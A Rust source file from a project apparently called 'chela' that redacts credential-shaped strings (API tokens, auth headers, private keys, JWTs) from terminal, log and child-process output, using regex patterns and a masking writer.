//! chela#1012/#1014: the credential-shape scrub shared by every terminal sink — tool-result
//! display (via `chela-context`'s `SecretRedactor::redact_for_display`) and the provider /
//! subprocess stderr lines ([`scrub_one_line`]). It lives here, in a crate with no chela-*
//! dependency, so the stderr writers in `chela-providers` and `chela-tools` share the exact
//! patterns the display path uses.
//!
//! Matches are mapped to the original text, overlapping spans are merged, and each merged
//! span is replaced once. A caller's known-value spans join the same merge, so a short known
//! value inside a token can no longer hide the rest of that token from the pattern pass.

use regex::Regex;
use std::ops::Range;
use std::sync::OnceLock;

thread_local! {
    static RULE_A: std::cell::Cell<Option<bool>> = const { std::cell::Cell::new(None) };
    /// The last staged New pass under main's rule set, for [`spans_by_alignment`].
    static MAIN_FLOOR: std::cell::RefCell<Option<(Vec<Span>, Vec<Span>)>> =
        const { std::cell::RefCell::new(None) };
    static EXTRAS: std::cell::Cell<bool> = const { std::cell::Cell::new(true) };
    #[cfg(test)]
    static HIDDEN_SPLITS: std::cell::Cell<bool> = const { std::cell::Cell::new(true) };
    static WITHHOLDS: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
    /// The last staged New passes with the PR 567 producers, each keyed by the spans the same
    /// pass gave without them (what the sink got, and hands [`spans_by_alignment`]).
    static EXTRA_PASS: std::cell::RefCell<Vec<ExtraPass>> = const { std::cell::RefCell::new(Vec::new()) };
}

#[cfg(test)]
thread_local! {
    /// chela#545: bytes the value readers of a credential key looked at, so that the
    /// linear-time test of rule A counts work (per test thread).
    static VALUE_READ: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

#[cfg(test)]
fn value_read(bytes: usize) {
    VALUE_READ.set(VALUE_READ.get() + bytes);
}

/// chela#512: a Square access token or OAuth secret, or a Docker personal access token. The
/// formats are fixed-length (22, 43 and 27 bytes after the prefix); the minimums are 22, 22
/// and 20. Stripe secret and restricted keys have 24 to 247 alphanumeric bytes after the
/// prefix. Each shape has a bounded match, so a run that holds several costs one pass.
const FINAL_SHAPES: &str = concat!(
    r"sq0atp-[0-9A-Za-z_\-]{22}|sq0csp-[0-9A-Za-z_\-]{22,43}|dckr_pat_[0-9A-Za-z_\-]{20,27}",
    r"|(?:sk|rk)_(?:live|test)_[0-9A-Za-z]{24,247}",
);

fn stripe_prefix(at: &[u8]) -> bool {
    matches!(
        at.get(..8),
        Some(b"sk_live_" | b"sk_test_" | b"rk_live_" | b"rk_test_")
    )
}

fn final_shapes() -> &'static regex::bytes::Regex {
    static RE: OnceLock<regex::bytes::Regex> = OnceLock::new();
    RE.get_or_init(|| regex::bytes::Regex::new(FINAL_SHAPES).expect("final shapes compile"))
}

/// chela#512: `bytes` with each Square, Docker or Stripe key replaced by its marker. It reads
/// only finished output, at the write where text leaves the process (the stream-json and
/// JSONL line, a terminal write, a stderr line), after every scrub and redactor stage ran;
/// nothing in this process reads its result and scrubs it again. It only adds spans: a
/// token's own bytes are replaced and nothing else changes (a marker holds no token, so a
/// marker is never touched and a second call is a no-op). A token glued to a word before it
/// is part of that word; what a run holds past the format's length, or a key name glued to
/// the token's end, is left as written, so a reader of the finished output (a consumer's
/// own scrub) still reads the text around a token as main wrote it.
fn final_mask_bytes(bytes: &[u8]) -> std::borrow::Cow<'_, [u8]> {
    let has = |needle: &[u8]| bytes.windows(needle.len()).any(|w| w == needle);
    if !(has(b"sq0") || has(b"dckr_pat_") || bytes.windows(8).any(stripe_prefix)) {
        return std::borrow::Cow::Borrowed(bytes);
    }
    let token = |c: &u8| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-');
    let mut out = Vec::with_capacity(bytes.len());
    let (mut from, mut any, mut pos) = (0, false, 0);
    while let Some(m) = final_shapes().find_at(bytes, pos) {
        pos = m.end();
        // Right after a token masked here is a start too (tokens written back to back).
        if !(word_starts(bytes, m.start()) || any && m.start() == from) {
            continue;
        }
        let stripe = stripe_prefix(&bytes[m.start()..]);
        let (label, prefix, min) = match (stripe, bytes[m.start()]) {
            (true, _) => ("stripe-key", 8, 8 + 24),
            (false, b's') => ("square-token", 7, 7 + 22),
            _ => ("docker-token", 9, 9 + 20),
        };
        // The run the key cut reads: the match and at most a key name after it.
        let window = &bytes[m.start()..bytes.len().min(m.end() + 24)];
        let run = window.iter().take_while(|c| token(c)).count();
        // r592b2 M1: another credential's prefix inside the match ends it there, so a reader
        // of the finished output still sees that credential whole; inside the shape's own
        // minimum, the run is left as written (as main writes it). A complete Stripe match
        // needs no split: its marker already covers the entire run.
        let other = if stripe && run == m.len() {
            None
        } else {
            (prefix..m.len()).find(|&k| credential_prefix(&bytes[m.start() + k..]))
        };
        if other.is_some_and(|k| k < min) {
            continue;
        }
        out.extend_from_slice(&bytes[from..m.start()]);
        out.extend_from_slice(format!("[REDACTED:{label}]").as_bytes());
        // A next token's prefix inside the match starts that token (written back to back).
        let next = (min..m.len()).find(|&k| {
            let at = &bytes[m.start() + k..];
            at.starts_with(b"sq0atp-")
                || at.starts_with(b"sq0csp-")
                || at.starts_with(b"dckr_pat_")
                || stripe_prefix(at)
                    && final_shapes()
                        .find(&at[..at.len().min(255)])
                        .is_some_and(|next| {
                            next.start() == 0
                                // Don't cut for a Stripe match that will be skipped.
                                && (!at.get(next.end()).is_some_and(token)
                                    || !(8..32).any(|k| credential_prefix(&at[k..])))
                        })
        });
        let end = next.unwrap_or(m.len()).min(other.unwrap_or(m.len()));
        from = m.start() + glued_key_cut(window, run, min).min(end);
        (pos, any) = (from, true);
    }
    if !any {
        return std::borrow::Cow::Borrowed(bytes);
    }
    out.extend_from_slice(&bytes[from..]);
    std::borrow::Cow::Owned(out)
}

/// chela#512 r592b2 M1: whether `at` starts with the prefix of a credential main's scrub
/// reads mid-word (GitHub, GitLab, OpenAI-style, Slack, AWS key id, Google API key).
fn credential_prefix(at: &[u8]) -> bool {
    const PREFIXES: [&[u8]; 6] = [b"github_pat_", b"glpat-", b"sk-", b"AKIA", b"ASIA", b"AIza"];
    PREFIXES.iter().any(|p| at.starts_with(p))
        || at.len() >= 4 && at.starts_with(b"gh") && b"pousr".contains(&at[2]) && at[3] == b'_'
        || at.len() >= 5 && at.starts_with(b"xox") && b"abposr".contains(&at[3]) && at[4] == b'-'
}

/// chela#512: whether a token may start at `at`: not glued to a token byte before it (that
/// is part of another word or value, whose own rule reads it), but a JSON escape before it
/// (`\n`, `\"`, `\u200b`, escaped once or more) is a boundary, as the text it encodes is.
fn word_starts(b: &[u8], at: usize) -> bool {
    let token = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-');
    let escape = |k: usize| k > 0 && b[k - 1] == b'\\';
    at == 0
        || !token(b[at - 1])
        || escape(at - 1) && matches!(b[at - 1], b'n' | b'r' | b't' | b'b' | b'f')
        || at >= 6
            && escape(at - 5)
            && b[at - 5] == b'u'
            && b[at - 4..at].iter().all(u8::is_ascii_hexdigit)
}

/// chela#512: where a token match of `len` bytes at the start of `rest` ends when a key
/// name is glued to its end (`dckr_pat_<27>_password=`, `sq0atp-<22>Proxy-Authorization:`):
/// before that name (and its `_`/`-`/`.`), if the token still has its `min` bytes, so the key
/// stays readable to a reader of the finished output (a consumer's own scrub, a person).
/// A name counts only where a key separator follows the match; else the whole match.
fn glued_key_cut(rest: &[u8], len: usize, min: usize) -> usize {
    const KEYS: &str = "proxy-authorization authorization x-api-key private-token password passwd \
        passphrase client_secret access_token refresh_token oauth_token oauth_signature credential \
        signature secret api_key apikey token";
    let separated = matches!(
        rest.get(len),
        Some(b'=' | b':' | b'"' | b'\'' | b'\\' | b' ' | b'\t')
    );
    if !separated {
        return len;
    }
    let token = rest[..len].to_ascii_lowercase();
    KEYS.split_whitespace()
        .filter(|k| token.ends_with(k.as_bytes()))
        .map(|k| {
            let mut cut = len - k.len();
            while cut > min && matches!(rest[cut - 1], b'_' | b'-' | b'.') {
                cut -= 1;
            }
            cut
        })
        .filter(|&cut| cut >= min)
        .min()
        .unwrap_or(len)
}

/// chela#512: [`final_mask_bytes`] for a finished text. Call it once, at the final write.
#[must_use]
pub fn final_mask(text: &str) -> std::borrow::Cow<'_, str> {
    match final_mask_bytes(text.as_bytes()) {
        std::borrow::Cow::Borrowed(_) => std::borrow::Cow::Borrowed(text),
        // Only whole ASCII token runs were replaced by ASCII markers.
        std::borrow::Cow::Owned(v) => std::borrow::Cow::Owned(String::from_utf8(v).expect("utf-8")),
    }
}

/// The markers [`final_mask`] writes.
const FINAL_MARKERS: [&str; 3] = [
    "[REDACTED:square-token]",
    "[REDACTED:docker-token]",
    "[REDACTED:stripe-key]",
];

/// chela#512: whether `text` holds a marker [`final_mask`] writes. A reader of a final
/// output can then tell it is not the text main's own stages produced.
#[must_use]
pub fn final_mask_marked(text: &str) -> bool {
    FINAL_MARKERS.iter().any(|marker| text.contains(marker))
}

/// chela#512: the one gate for text read back from another chela process's final output (a
/// child's stderr log; a JSON line of an events log or spool goes through [`ChildLine`]).
/// Text that holds a [`final_mask`] marker is not what main's stages produced, and
/// scrubbing it again can show bytes main's reader hid, so it is withheld whole as
/// `[REDACTED:<label>]` (fail closed). `cut`: `text` is the end of a longer file, so a
/// window that starts inside a marker (any non-empty proper suffix of one) is withheld too.
/// Text without either is returned unchanged.
#[must_use]
pub fn child_output<'a>(text: &'a str, cut: bool, label: &str) -> std::borrow::Cow<'a, str> {
    let starts_inside = || {
        FINAL_MARKERS
            .iter()
            .any(|marker| (1..marker.len()).any(|i| text.starts_with(&marker[i..])))
    };
    if final_mask_marked(text) || (cut && starts_inside()) {
        std::borrow::Cow::Owned(format!("[REDACTED:{label}]"))
    } else {
        std::borrow::Cow::Borrowed(text)
    }
}

/// chela#512: one JSON line of a file another chela process wrote at its final write (an
/// events log, a session spool), parsed. Every string in it, object keys included, has been
/// through [`child_output`] (`cut` false); a reader cannot get the raw text back out, so no
/// field of the line can skip the gate.
#[derive(Debug, Clone, PartialEq)]
pub struct ChildLine(serde_json::Value);

impl ChildLine {
    /// The gated line, or `None` when `line` is not JSON. `label` names the withheld text.
    #[must_use]
    pub fn parse(line: &[u8], label: &str) -> Option<Self> {
        let mut value = serde_json::from_slice(line).ok()?;
        gate_strings(&mut value, label);
        Some(Self(value))
    }

    #[must_use]
    pub fn get(&self, key: &str) -> Option<&serde_json::Value> {
        self.0.get(key)
    }

    #[must_use]
    pub fn str(&self, key: &str) -> Option<&str> {
        self.0.get(key)?.as_str()
    }

    #[must_use]
    pub fn value(&self) -> &serde_json::Value {
        &self.0
    }

    #[must_use]
    pub fn into_value(self) -> serde_json::Value {
        self.0
    }

    /// The gated line read as `T`.
    #[must_use]
    pub fn typed<T: serde::de::DeserializeOwned>(self) -> Option<T> {
        serde_json::from_value(self.0).ok()
    }
}

fn gate_strings(value: &mut serde_json::Value, label: &str) {
    let gate = |text: &mut String| {
        if let std::borrow::Cow::Owned(withheld) = child_output(text, false, label) {
            *text = withheld;
        }
    };
    match value {
        serde_json::Value::String(text) => gate(text),
        serde_json::Value::Array(items) => items.iter_mut().for_each(|v| gate_strings(v, label)),
        serde_json::Value::Object(map) => {
            *map = std::mem::take(map)
                .into_iter()
                .map(|(mut key, mut v)| {
                    gate(&mut key);
                    gate_strings(&mut v, label);
                    (key, v)
                })
                .collect();
        }
        _ => {}
    }
}

/// chela#512: a writer that applies [`final_mask`] at the final write. A formatted write
/// (`write!`, one whole line or sequence) is masked and written at once, so a failed write
/// still fails as a write; raw byte writes go out a whole line at a time (a partial last line
/// is held until more bytes, `flush` or drop), so a token split over several writes is still
/// one run.
pub struct FinalMaskWriter<W: std::io::Write> {
    inner: W,
    held: Vec<u8>,
}

impl<W: std::io::Write> FinalMaskWriter<W> {
    pub fn new(inner: W) -> Self {
        Self {
            inner,
            held: Vec::new(),
        }
    }

    fn release(&mut self) -> std::io::Result<()> {
        if self.held.is_empty() {
            return Ok(());
        }
        let held = std::mem::take(&mut self.held);
        self.inner.write_all(&final_mask_bytes(&held))
    }
}

impl<W: std::io::Write> std::io::Write for FinalMaskWriter<W> {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.held.extend_from_slice(buf);
        // Whole lines go out now (no token holds a line break): only a partial last line is
        // held, so output is not delayed to exit (a stalled stderr must not block teardown).
        if let Some(end) = self.held.iter().rposition(|&b| b == b'\n') {
            let rest = self.held.split_off(end + 1);
            let lines = std::mem::replace(&mut self.held, rest);
            self.inner.write_all(&final_mask_bytes(&lines))?;
        }
        Ok(buf.len())
    }

    fn write_fmt(&mut self, args: std::fmt::Arguments<'_>) -> std::io::Result<()> {
        let text = std::fmt::format(args);
        self.held.extend_from_slice(text.as_bytes());
        self.release()
    }

    fn flush(&mut self) -> std::io::Result<()> {
        self.release()?;
        self.inner.flush()
    }
}

impl<W: std::io::Write> Drop for FinalMaskWriter<W> {
    /// Only held bytes are written and flushed: a drop with nothing held touches nothing (a
    /// stderr another thread holds while a stalled write blocks must not block teardown).
    fn drop(&mut self) {
        if !self.held.is_empty() {
            let _ = std::io::Write::flush(self);
        }
    }
}

/// A staged pass's spans without the PR 567 producers, and the pass with them.
type ExtraPass = (Vec<Span>, (Vec<Span>, Vec<Span>));

/// The spans of a staged pass's result: its pair, or its one span list.
fn pass_spans(r: &dyn std::any::Any) -> Option<(Vec<Span>, Vec<Span>)> {
    r.downcast_ref::<(Vec<Span>, Vec<Span>)>()
        .cloned()
        .or_else(|| {
            r.downcast_ref::<Vec<Span>>()
                .map(|v| (v.clone(), Vec::new()))
        })
}

fn same_spans(a: &[Span], b: &[Span]) -> bool {
    a.len() == b.len()
        && a.iter()
            .zip(b)
            .all(|(a, b)| a.range == b.range && a.label == b.label && a.known == b.known)
}

/// chela#541: whether the producers this change adds run ([`without_extras`] turns them off).
fn extras() -> bool {
    EXTRAS.with(std::cell::Cell::get)
}

/// Run `f` without the span producers chela#440/#541 (PR 567) adds: every sink then gives the
/// exact output of the code before it. Each of those producers runs apart from main's rules,
/// on the original text, and its spans only join main's (a union), so a sink's masks with
/// them are a superset of its masks without them, which the superset tests check.
#[doc(hidden)]
pub fn without_extras<R>(f: impl FnOnce() -> R) -> R {
    struct Restore(bool);
    impl Drop for Restore {
        fn drop(&mut self) {
            EXTRAS.with(|c| c.set(self.0));
        }
    }
    let _restore = Restore(EXTRAS.with(|c| c.replace(false)));
    f()
}

/// Opt in to whole-text withholding for final display fields on this thread. This scope
/// stays off when `CHELA_SUBAGENT` is set.
#[doc(hidden)]
pub fn whole_text<R>(f: impl FnOnce() -> R) -> R {
    if std::env::var_os("CHELA_SUBAGENT").is_some() {
        return f();
    }
    with_withholds(true, f)
}

fn with_withholds<R>(enabled: bool, f: impl FnOnce() -> R) -> R {
    struct Restore(bool);
    impl Drop for Restore {
        fn drop(&mut self) {
            WITHHOLDS.with(|c| c.set(self.0));
        }
    }
    let _restore = Restore(WITHHOLDS.with(|c| c.replace(enabled)));
    f()
}

/// chela#44 round 3b: the rule-A mode on this thread: `None` both, `Some(false)` every rule
/// but rule A (shipped main's full rule set), `Some(true)` rule A alone.
fn rule_a_mode() -> Option<bool> {
    RULE_A.with(std::cell::Cell::get)
}

fn with_rule_a<R>(mode: Option<bool>, f: impl FnOnce() -> R) -> R {
    struct Restore(Option<bool>);
    impl Drop for Restore {
        fn drop(&mut self) {
            RULE_A.with(|c| c.set(self.0));
        }
    }
    let _restore = Restore(RULE_A.with(|c| c.replace(mode)));
    f()
}

/// Run `f` with every rule but chela#44 rule A: the full origin/main rule set, the reference
/// the superset tests hold each sink to.
#[doc(hidden)]
pub fn without_rule_a<R>(f: impl FnOnce() -> R) -> R {
    with_rule_a(Some(false), f)
}

/// chela#44 rule A's spans on `text` and on its [`escape_view`] (none under
/// [`without_rule_a`]).
fn rule_a_spans(text: &str) -> Vec<Span> {
    if rule_a_mode() == Some(false) || current_only() == Some(Only::Main) {
        return Vec::new();
    }
    with_rule_a(Some(true), || {
        let mut spans = base_spans(text, &mut Vec::new(), Rules::New);
        if let Some(view) = escape_view(text) {
            spans.extend(snap(
                base_spans(&view, &mut Vec::new(), Rules::New),
                text,
                &view,
            ));
        }
        spans
    })
}

/// Which rules a pass reads. `Main` is the rule set of origin/main before chela#66, #67 and #54,
/// unchanged: every public entry point runs it, and then `New` on top, so no byte it hides can
/// show (each result is main's masks plus more, never a different set). `New` adds the
/// structural rules: a JSON-escaped line break is a line break, a YAML block value is masked
/// whole, an unknown scheme's token is read whole, and a marker exempts only its own bytes.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Rules {
    Main,
    New,
}

/// Which rule set a scope reads alone (see [`only_rules`]). Outside such a scope every public
/// entry reads both.
#[doc(hidden)]
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Only {
    /// Origin/main's rules, unchanged: the reference every sink must stay a superset of.
    Main,
    /// The chela#66 #67 #54 rules alone.
    New,
}

thread_local! {
    static ONLY: std::cell::Cell<Option<Only>> = const { std::cell::Cell::new(None) };
}

/// Run `f` with [`pattern_spans`] reading `only` alone on this thread. A multi-step sink
/// (one that masks, rewrites the text, and masks again) runs main's whole pipeline this way
/// to get main's output, then adds the new masks over that output, so a new mask never
/// changes the text main's rules read (chela#66 fix round 1).
///
/// chela#44 round 3c: a staged sink's New pass (its spans on the original and on main's
/// output) also runs under main's exact rule set ([`without_rule_a`]); that result is kept
/// for the sink's [`spans_by_alignment`], which joins it, so no sink can show a byte main's
/// rule set masks.
pub fn only_rules<R: 'static>(only: Only, f: impl Fn() -> R) -> R {
    MAIN_FLOOR.with(|c| c.take());
    let head = in_scope(only, &f);
    if only == Only::New && rule_a_mode().is_none() {
        let floor: Box<dyn std::any::Any> = Box::new(without_rule_a(|| in_scope(only, &f)));
        if let Ok(pair) = floor.downcast::<(Vec<Span>, Vec<Span>)>() {
            MAIN_FLOOR.with(|c| c.replace(Some(*pair)));
        }
        // PR 567: the sink gets this pass without the new producers, so every later stage of
        // it (a re-run on text these spans mask) reads what it read before them; the pass with
        // them is kept, by the spans the sink got, and joins when the sink places those.
        if let Some(with) = pass_spans(&head).filter(|_| extras()) {
            let base = without_extras(|| in_scope(only, &f));
            if let Some((key, _)) = pass_spans(&base) {
                EXTRA_PASS.with(|c| {
                    let mut c = c.borrow_mut();
                    if c.len() >= 8 {
                        c.remove(0);
                    }
                    c.push((key, with));
                });
                return base;
            }
        }
    }
    head
}

fn in_scope<R>(only: Only, f: impl FnOnce() -> R) -> R {
    struct Restore(Option<Only>);
    impl Drop for Restore {
        fn drop(&mut self) {
            ONLY.with(|c| c.set(self.0));
        }
    }
    let _restore = Restore(ONLY.with(|c| c.replace(Some(only))));
    f()
}

/// The scope [`only_rules`] set on this thread, if any.
#[must_use]
pub fn current_only() -> Option<Only> {
    ONLY.with(std::cell::Cell::get)
}

/// One span to replace with `[REDACTED:<label>]`. `known` marks a caller-supplied
/// known-value span: its label wins when it covers the whole merged span.
#[derive(Debug, Clone)]
pub struct Span {
    pub range: Range<usize>,
    pub label: String,
    pub known: bool,
}

/// The auth-header pattern up to the first value character (its `s` group still open). The
/// [`PATTERNS`] entry closes `s` with the bounded value run; W3-B's [`header_head`] closes it
/// at once, so both read one definition.
macro_rules! auth_header_head {
    () => {
        r#"(?i)\b(?:authorization|proxy-authorization|x-api-key|private-token)\\?["']?\s*(?:=>|[:=])(?:\s|\\[rnt])*\\?(?P<q>["'])?(?P<s>[^\s"'\\]"#
    };
}

/// Well-known credential shapes, in priority order. A pattern with a named group `s`
/// replaces only that group (the header name, the auth scheme, the URL scheme stay
/// readable); otherwise the whole match goes. Anchored with minimum lengths, so prose such
/// as "invalid token" or "Authorization required" is left alone. The generic `key=value`
/// heuristic is deliberately absent: it matches source code and fixtures far more than
/// secrets. The GitHub/GitLab/Slack/AWS prefixes are distinctive enough to match mid-word,
/// so a token glued to the surrounding text does not escape.
const PATTERNS: [(&str, &str); 23] = [
    // `_` in the run (B11 r2, N3): back-to-back tokens become one span.
    (r"gh[pousr]_[A-Za-z0-9_]{20,}", "github-token"),
    (r"github_pat_[A-Za-z0-9_]{20,}", "github-token"),
    (r"glpat-[A-Za-z0-9_\-]{20,}", "gitlab-token"),
    (r"\bsk-(?:ant-|proj-)?[A-Za-z0-9_\-]{20,}", "api-key"),
    // Glued to a preceding word: the distinctive sub-prefixes, or a bare mixed-case or
    // digit-bearing run (`glued_sk_is_key` drops an all-lowercase `task-…`).
    (
        r"sk-(?:ant-|proj-|svcacct-|admin-)[A-Za-z0-9_\-]{20,}",
        "api-key",
    ),
    (r"sk-[A-Za-z0-9]{20,}", "api-key"),
    (r"xox[abposr]-[A-Za-z0-9\-]{10,}", "slack-token"),
    // One optional extra character: a 17th upper-case/digit means the run is a longer word
    // (`ASIAPACIFIC…`), not a key id ([`pattern_spans`] drops that match). Known trade-off
    // (chela#1075, documented not fixed): a real 20-character key id glued to a further
    // upper-case/digit run is read as a longer word and left visible; the id alone is not a
    // secret (it needs the secret key), and masking it would hide ordinary upper-case words.
    (r"(?:AKIA|ASIA)[A-Z0-9]{16}[A-Z0-9]?", "aws-key-id"),
    // An optional quote closes the name and opens the value (JSON, a Python dict,
    // `name="v"`), and whitespace may precede the separator. A JSON-escaped fold (`\r\n\t`
    // as text) may follow it (chela#1295). A quote may be
    // backslash-escaped (JSON inside a JSON string), so the value also ends at a backslash.
    // A QUOTED value (group `q`) ends at its closing quote; an unquoted one is bounded by
    // [`unquoted_header_len`] to a scheme word plus one token, so the mask never hides the
    // command text that follows it (B21 round 1).
    (
        concat!(auth_header_head!(), r#"[^"'\\\r\n]{0,8192})"#),
        "auth-header",
    ),
    // `[ \t]+`, not `\s+`: a value on the next line is not this keyword's value. A quote
    // (possibly backslash-escaped) may open the value. [`pattern_spans`] keeps a `token`
    // match only when its value looks like a key.
    (
        r#"(?i)\b(?P<k>bearer|basic|token)[ \t]+\\?["']?(?P<s>[A-Za-z0-9._~+/=\-]{16,})"#,
        "auth",
    ),
    // The whole key — through its END marker, or to the end of the text when there is
    // none (a one-line `\n`-escaped or cut-off key) — PGP blocks included.
    (
        r"(?i)-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----(?s:.*?)(?:-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----|\z)",
        "private-key",
    ),
    (
        r"\b(?i:[a-z][a-z0-9+.\-]*)://(?P<s>[^/\s:@]+:[^/\s@]+|[A-Za-z0-9_\-]{20,})@",
        "userinfo",
    ),
    (
        r"\beyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]+",
        "jwt",
    ),
    (r"xapp-[A-Za-z0-9\-]{10,}", "slack-token"),
    (r"gl(?:ptt|dt|rt)-[A-Za-z0-9_\-]{20,}", "gitlab-token"),
    // Only the value goes; the name stays readable.
    (
        r#"(?i)\baws_secret_access_key\\?["']?\s*[:=]\s*\\?["']?(?P<s>[A-Za-z0-9/+=]{40})"#,
        "aws-secret",
    ),
    // A PuTTY key file: through the `Private-MAC:` line, or to the end of the text.
    (
        r"PuTTY-User-Key-File-\d+:(?s:.*?)(?:Private-MAC:[^\r\n]*|\z)",
        "private-key",
    ),
    // B21 (chela#1075): a header name and its value as two elements of an array or tuple
    // (`["Authorization", "v"]`); only the value goes.
    (
        r#"(?i)[\[(]\s*\\?["'](?:authorization|proxy-authorization|x-api-key|private-token)\\?["']\s*,\s*\\?["'](?P<s>[^"'\\\r\n]+)"#,
        "auth-header",
    ),
    // B21: `token` with an explicit separator (`token=v`, `"token": "v"`) is a strong signal,
    // so an all lower-case value goes too. `\b` keeps `tokenizer` and `max_token` out.
    (
        r#"(?i)\btoken\\?["']?[ \t]*[:=][ \t]*\\?["']?(?P<s>[A-Za-z0-9._~+/=\-]{16,})"#,
        "auth",
    ),
    // chela#1295 (defence in depth): an unambiguous credential name as a whole token, outside
    // any header, written `name=value` with no blank around `=` (`password = 'x'` is code or
    // SQL); a JSON-escaped `\n`/`\r`/`\t` counts as a boundary. `password`/`passwd` may carry
    // a `-`/`_`/`.` prefix (`--password`, `db_password`); `signature`/`credential` only with
    // one (`X-Amz-Signature`). Generic words (`response`, `nonce`, `token`) are masked only
    // inside an auth header. [`pattern_spans`] masks the value: a quoted string at any escape
    // depth, or a bare run that looks like a credential.
    (
        r"(?i)(?:(?:^|[^A-Za-z0-9_.+\-]|\\[nrt])(?P<k1>oauth_signature|oauth_token|client_secret|access_token|refresh_token)|(?:^|[^A-Za-z0-9+]|\\[nrt])(?P<k2>(?:(?:[A-Za-z0-9]*[_.\-]+)?(?:password|passwd)|[A-Za-z0-9]*[_.\-]+(?:signature|credential))))=(?P<s>)",
        "auth-param",
    ),
    // chela#44 rule A ([`Rules::New`] only): a key whose name ENDS in a credential word owns
    // its value at any length, `name=value` or a quoted value after `name:` (JSON, YAML).
    // chela#440: a CSI sequence (an SGR colour code, colon sub-parameters included, an erase,
    // a private mode) is a boundary before the key, read from its `[`, so the raw
    // `\x1b[31mtoken=v`, the caret `^[[31m` and the `[31m` a sanitizer leaves all count; so is
    // a JSON `\uXXXX` escape (`\u0007credential=v`, an OSC title's BEL inside a JSON string).
    // chela#485: a URL query parameter named `key` or `sig` is a credential key too (`k3`),
    // read the same way: after `?`, `&`, `;`, `#`, `&amp;`, JSON's `\u0026` or a percent-encoded
    // `?`/`&`, with `=` or `%3D`.
    (
        r#"(?i)(?:(?:^|[^A-Za-z0-9+]|\\[nrt]|\\u[0-9A-Fa-f]{4}|(?:\^\[)?\[[0-9;:?<=>]*[A-Za-z])(?P<k2>(?:[A-Za-z0-9]*[_.\-]+)?(?:password|passwd|pwd|secret|token|api[_-]?key|signature|credential|passphrase))(?:=|(?P<c>\\?["']?[ \t]*:)[ \t]*)|(?:[?&;#]|&amp;|\\u0026|%3[Ff]|%26)(?P<k3>key|sig)(?:=|%3[Dd]))(?P<s>)"#,
        "auth-param",
    ),
    // chela#541 ([`Rules::New`] only): a Google API key, glued to a word or not.
    (r"AIza[0-9A-Za-z_\-]{35,}", "google-api-key"),
    // chela#512 ([`Rules::New`] only): a JWT glued to a word character (`tokeneyJ…`,
    // `x_eyJ…`), which the `\b` of main's JWT shape above refuses.
    (
        r"eyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]+",
        "jwt",
    ),
];

/// chela#1075: whether `label` is one of the labels [`pattern_spans`] emits.
#[must_use]
pub fn is_pattern_label(label: &str) -> bool {
    PATTERNS.iter().any(|(_, l)| *l == label)
}

/// chela#541: the length of the `[REDACTED:<label>]` mark `text` starts with, when the label is
/// one this code writes: a pattern label, `unaligned`, or a name `known` holds (a registered
/// value's). Any other bracketed text is plain text.
#[must_use]
pub fn genuine_marker_len(text: &str, known: &dyn Fn(&str) -> bool) -> Option<usize> {
    let label = text.strip_prefix("[REDACTED:")?;
    let len = label.find(']')?;
    let label = &label[..len];
    (is_pattern_label(label) || label == "unaligned" || known(label)).then_some(len + 11)
}

/// chela#1371: whether `label` is a shape the redactor can write between `[REDACTED:` and
/// `]`, so a display cut keeps it whole. A label is a pattern label or a secret key; keys
/// are not charset-validated (`parse_dotenv_line` trims only), so `.`, `/`, spaces, `[`, a
/// trailing `]` and non-ASCII are all legitimate. The only thing refused is the substring
/// `[REDACTED:`: an opener whose label swallowed a later `[REDACTED:` is not a marker, so a
/// cut can never pair a forged opener with a real one (chela#1357). This is the ONE label
/// predicate `chela-context`'s redactor and `chela-transport`'s cut share, so the two
/// cannot drift (chela#1371 r3).
#[must_use]
pub fn is_marker_label(label: &str) -> bool {
    !label.is_empty() && !label.contains("[REDACTED:")
}

/// Index of the bare glued `sk-` pattern in [`PATTERNS`].
const GLUED_SK: usize = 5;
/// Index of the `(?:AKIA|ASIA)` key-id pattern in [`PATTERNS`].
const AWS_KEY_ID: usize = 7;
/// Index of the auth-header pattern in [`PATTERNS`].
const AUTH_HEADER: usize = 8;
/// Index of the `bearer|basic|token` pattern in [`PATTERNS`].
const AUTH_WORD: usize = 9;
/// Index of the array/tuple auth-header pattern in [`PATTERNS`].
const AUTH_TUPLE: usize = 17;
/// Index of the auth-parameter pattern in [`PATTERNS`].
const AUTH_PARAM: usize = 19;
/// Index of the chela#44 rule-A pattern in [`PATTERNS`] (read by [`Rules::New`] only).
const AUTH_PARAM_A: usize = 20;
/// The first of the [`PATTERNS`] after rule A: shapes only [`Rules::New`] reads, so main's
/// rule set (the reference every sink stays a superset of) is unchanged by them.
const NEW_SHAPES: usize = 21;

fn patterns() -> &'static [(Regex, &'static str)] {
    static COMPILED: OnceLock<Vec<(Regex, &'static str)>> = OnceLock::new();
    COMPILED.get_or_init(|| {
        PATTERNS
            .iter()
            .map(|(re, label)| (Regex::new(re).expect("credential pattern compiles"), *label))
            .collect()
    })
}

/// A bare `sk-` run glued to a word is a key when (a) the run carries an uppercase letter,
/// (b) the `sk-` follows a percent-escape (`key%3Dsk-…`, a URL-encoded `key=`), or (c) the
/// run carries an ASCII digit and the character before `sk-` is not an ASCII vowel. English
/// words ending in `-sk` (task, subtask, disk, desk, risk, mask, kiosk, dusk) have a vowel
/// there: `subtask-0123…abcdef` and `task-abcdefghijklmnopqrstu` are prose, `xsk-0123…` and
/// `xsk-AbC…` are not.
fn glued_sk_is_key(text: &str, m: &regex::Match<'_>) -> bool {
    let run = &m.as_str()[3..];
    if run.chars().any(|c| c.is_ascii_uppercase()) {
        return true;
    }
    let before = &text.as_bytes()[..m.start()];
    if before.len() >= 3
        && before[before.len() - 3] == b'%'
        && before[before.len() - 2].is_ascii_hexdigit()
        && before[before.len() - 1].is_ascii_hexdigit()
    {
        return true;
    }
    run.chars().any(|c| c.is_ascii_digit())
        && before
            .last()
            .is_some_and(|b| !matches!(b.to_ascii_lowercase(), b'a' | b'e' | b'i' | b'o' | b'u'))
}

